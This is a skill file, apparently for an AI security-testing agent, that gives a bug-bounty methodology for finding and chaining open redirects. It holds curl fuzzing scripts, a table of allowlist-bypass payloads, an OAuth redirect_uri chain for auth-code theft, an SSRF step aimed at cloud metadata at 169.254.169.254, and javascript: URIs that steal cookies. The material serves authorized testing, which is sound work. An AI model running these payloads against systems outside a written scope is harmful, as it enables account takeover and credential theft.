---
name: hunt-open-redirect
description: 'Hunts open redirect (unvalidated redirect/forward) on web applications — any
  parameter that controls where the user is sent after an action: redirect=/next=/url=/return=/
  returnTo=/continue=/dest=/redirect_uri=/callback=/checkout_url=, on login/logout, OAuth/SSO
  authorize endpoints, language switchers, and payment flows. Covers parameter-based and
  JS-based redirects, allowlist/parser bypasses (protocol-relative //evil.com, backslash
  \evil.com, at-sign target.com@evil.com, fragment/whitespace/null-byte, subdomain and
  double-encoding tricks), and the chains that make it matter: open redirect → OAuth auth-code
  / token theft → account takeover, → SSRF when the 302 is followed server-side, → phishing
  with a trusted brand domain, → session fixation. Standalone severity is Low; chained it is
  High/Critical. Use when testing a redirect/next/return/redirect_uri parameter, hunting open
  redirect, or escalating one into OAuth ATO, SSRF, or phishing. Activates for ?redirect=/
  ?next=/?redirect_uri= params, /logout?returnTo=, /oauth/authorize, openredirex, and qsreplace.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- open-redirect
- web-application
- oauth
- account-takeover
- ssrf-chain
- phishing
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1566
- OWASP-A01
- CWE-601
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1566
- T1566.002
owasp:
- A01:2021-Broken-Access-Control
related_skills:
- hunt-ssrf
- hunt-oauth
- hunt-xss
---
# Hunt: Open Redirect

## When to Use

Use this skill when the target has any parameter that controls where the user is sent after an
action — `?redirect=`, `?next=`, `?url=`, `?return=`, `?returnTo=`, `?redirect_uri=`,
`?callback=`, `?checkout_url=` — on login/logout flows, OAuth/SSO authorize endpoints, language
switchers, payment redirects, or password-reset emails.

Open redirect **alone** is Low on most programs. Its value comes from chaining, and the highest
target is any OAuth authorization endpoint with a configurable `redirect_uri`:

- **Open redirect → OAuth auth-code / token theft → account takeover.** A redirect on a trusted
  domain used as the `redirect_uri` leaks the auth code to the attacker. Critical (ATO).
- **Open redirect → SSRF.** If the 302 is followed *server-side* (image proxy, link preview),
  the redirect reaches `169.254.169.254` and cloud metadata.
- **Open redirect → phishing.** The URL starts with `target.com`, so users trust it.
- **Open redirect → session fixation.** Force a login flow with a pre-set session.

**Authorization:** only test targets covered by an explicit, written engagement scope. Do not
send live redirect links to real users; demonstrate with your own browser/account and a domain
you control. OAuth-chain testing touches auth tokens — keep it to test accounts you own.

## Prerequisites

- A domain/host you control as the redirect target (use a real owned domain, not `evil.com`
  literally, so the `Location` header unambiguously proves the redirect).
- `gf` + `qsreplace` for candidate extraction and payload substitution; `openredirex` and
  `nuclei` for automation.
- `curl` configured to **not** follow redirects (`--max-redirs 0`) so you read the raw
  `Location` header.
- For chains: a Burp Collaborator / interactsh listener (SSRF leg) and an OAuth test account.

## The Reflection Gate (read first)

Open redirect is one of the easiest bugs to *over-claim*. Confirm the server actually emits an
attacker-controlled destination — not that a parameter merely exists.

**NOT confirmation:**
- The parameter is present and the page loads — without a controlled `Location`, nothing fired.
- A relative `Location: /dashboard` — the value was ignored or rewritten; not an open redirect.
- Your URL echoed in the HTML body but not in a `Location` header or a JS `location=` sink —
  reflection, not redirection.

**IS confirmation:**
- `Location:` (or `Refresh:`) header points to **your** controlled external origin, and a
  browser follows it off-site.
- A client-side sink (`window.location = userInput`, `location.href = …`) navigates the browser
  to your origin.

**Workflow:** test with `--max-redirs 0`, read the raw `Location`, confirm it is your origin
(not a path on the target), then verify a real browser leaves the site. For the OAuth chain,
confirm the auth code actually lands on your host before claiming ATO.

## Workflow

### Step 1 — Discover redirect parameters
```bash
cat recon/$TARGET/urls.txt | gf redirect > recon/$TARGET/redirect-candidates.txt
grep -E "(\?|&)(redirect|next|url|return|returnTo|continue|dest|destination|go|forward|location|target|redir|redirect_uri|callback|checkout_url|success_url|cancel_url)=" \
  recon/$TARGET/urls.txt >> recon/$TARGET/redirect-candidates.txt
```
Also check `/logout?returnTo=`, `/login?next=`, `/sso?callback=`.

### Step 2 — Basic test (read the Location header)
```bash
DEST="https://YOUR-DOMAIN.example"
cat recon/$TARGET/redirect-candidates.txt | qsreplace "$DEST" | while read url; do
  LOC=$(curl -s -I --max-redirs 0 "$url" | grep -i "^location:")
  [ -n "$LOC" ] && echo "$LOC | $url"
done
```

### Step 3 — Bypass an allowlist / parser
```bash
BASE="https://$TARGET/redirect?url="
for P in \
  "https://YOUR-DOMAIN.example" \
  "//YOUR-DOMAIN.example" \
  "/\\YOUR-DOMAIN.example" \
  "https://$TARGET@YOUR-DOMAIN.example" \
  "https://YOUR-DOMAIN.example%23.$TARGET" \
  "https://YOUR-DOMAIN.example%09" ; do
  LOC=$(curl -s -I --max-redirs 0 "${BASE}${P}" | grep -i "^location:")
  echo "$P -> $LOC"
done
```

### Step 4 — OAuth chain (the payout case)
If the target has OAuth and `redirect_uri` accepts a path that itself open-redirects, the auth
code leaks to your origin:
```bash
grep -i "oauth\|authorize\|redirect_uri" recon/$TARGET/urls.txt | head -20
# Normal: redirect_uri=https://target.com/callback
# Attack: redirect_uri=https://target.com/redirect?url=https://YOUR-DOMAIN.example
curl -sv "https://$TARGET/oauth/authorize?response_type=code&client_id=CLIENT_ID&\
redirect_uri=https://$TARGET/redirect%3Furl%3Dhttps%3A%2F%2FYOUR-DOMAIN.example" 2>&1 | grep -i "location:"
```
Confirm a real auth code reaches your host, then exchange it for a token to prove ATO.

### Step 5 — Server-side redirect → SSRF
If the app fetches the redirect target server-side (302 follow in an image proxy / link
preview), point it at cloud metadata via your redirector:
```bash
curl -s "https://$TARGET/proxy?url=https://YOUR-DOMAIN.example/r"   # /r 302s to 169.254.169.254
curl -s "https://$TARGET/fetch?url=http://169.254.169.254/latest/meta-data/" -H "Cookie: $SESSION"
```

### Step 6 — JS-based redirect
Where the redirect is client-side, a `javascript:`/`data:` URI becomes single-click XSS:
```
?redirect=javascript:window.location='https://YOUR-DOMAIN.example'
?redirect=javascript:alert(document.cookie)
```

## Payload / Bypass Reference

| Technique | Payload |
|-----------|---------|
| Basic | `https://YOUR-DOMAIN.example` |
| Protocol-relative | `//YOUR-DOMAIN.example` |
| Backslash | `/\YOUR-DOMAIN.example` |
| At-sign confusion | `https://target.com@YOUR-DOMAIN.example` |
| Double slash + encoding | `//YOUR-DOMAIN.example/%2F..` |
| URL encoding | `%2FYOUR-DOMAIN.example` |
| Null byte | `YOUR-DOMAIN.example%00target.com` |
| Whitespace | `YOUR-DOMAIN.example%09` / `%20` |
| Fragment | `https://YOUR-DOMAIN.example#.target.com` |
| Subdomain trust | `https://target.com.YOUR-DOMAIN.example` |
| JavaScript URI | `javascript:window.location='https://YOUR-DOMAIN.example'` |
| Data URI | `data:text/html,<script>window.location='https://YOUR-DOMAIN.example'</script>` |

Automation:
```bash
pip3 install openredirex
openredirex -l recon/$TARGET/redirect-candidates.txt -p YOUR-DOMAIN.example
nuclei -u https://$TARGET -t http/exposures/ -tags redirect -severity medium,high
cat recon/$TARGET/urls.txt | gf redirect | qsreplace "https://YOUR-DOMAIN.example" | \
  xargs -I{} curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" --max-redirs 0 {}
```

## Validation Gate (before reporting)

Confirm all three — the grounding gate that separates a finding from a guess:

1. **What can the attacker do now?** Show a `Location` header (or JS sink) that sends the browser
   to **your** origin off-site — not a path on the target, not a body reflection. For a chain,
   show the auth code landing on your host or the SSRF callback firing.
2. **What does the victim lose?** Standalone redirect is Low — phishing reach only. It becomes
   High/Critical only when you demonstrate OAuth code/token theft (ATO), server-side SSRF to
   internal/metadata, or session fixation. Name the chain; don't file Low as Critical.
3. **Reproducible in 10 minutes from scratch?** A single crafted link plus a browser (or
   `curl --max-redirs 0`) reproduces it, and a second person follows the same steps to your
   controlled destination.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Open redirect** | App sends the user to an attacker-controlled URL via an unvalidated parameter |
| **redirect_uri** | OAuth/SSO callback target; loose validation here turns a redirect into ATO |
| **Protocol-relative URL** | `//host` — inherits the current scheme and leaves the origin; common bypass |
| **Server-side redirect** | The app *follows* the 302 itself — converts open redirect into SSRF |
| **Auth-code theft** | Open redirect on `redirect_uri` delivers the OAuth code to the attacker |

## Tools & Systems

- **gf + qsreplace** — extract redirect candidates and substitute payloads at scale
- **openredirex** — bypass-payload fuzzer for redirect parameters
- **nuclei** — templated redirect detection
- **curl --max-redirs 0** — read the raw `Location` header without following it
- **Burp Collaborator / interactsh** — confirm the SSRF leg when the 302 is followed server-side

## Common Pitfalls

- **Filing a standalone redirect as Critical.** On most programs it is Low — only the chain
  (OAuth ATO, SSRF, session fixation) earns High+. State the chain you actually demonstrated.
- **Reading the body instead of the header.** Reflection in HTML is not redirection — require a
  `Location`/`Refresh` header or a JS `location=` navigation.
- **Letting curl follow redirects.** Without `--max-redirs 0` you can't see the controlled
  `Location` cleanly. Always disable following.
- **Assuming a relative Location is the bug.** `Location: /dashboard` means your value was
  rejected or rewritten — not an open redirect.
- **Stopping before the OAuth proof.** "The `redirect_uri` accepts my URL" is not ATO — show the
  auth code reaching your host and exchanging for a token.

## Related Skills & Chains

- **hunt-oauth** — open redirect on a `redirect_uri` turns Low into Critical ATO: the auth code
  lands on your origin → exchange for a token.
- **hunt-ssrf** — when the 302 is followed server-side (image proxy, link preview), the redirect
  reaches `http://169.254.169.254/latest/meta-data/` → cloud creds; open redirects also feed the
  redirect-chain allowlist bypass in hunt-ssrf.
- **hunt-xss** — `javascript:` in a client-side redirect parameter is single-click XSS:
  `?redirect=javascript:alert(document.cookie)`.
- Pairs with Hannibal's dork `params_redirect` category: dorks surface candidate
  `?redirect=`/`?next=`/`?url=` parameters; this skill confirms and chains them.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
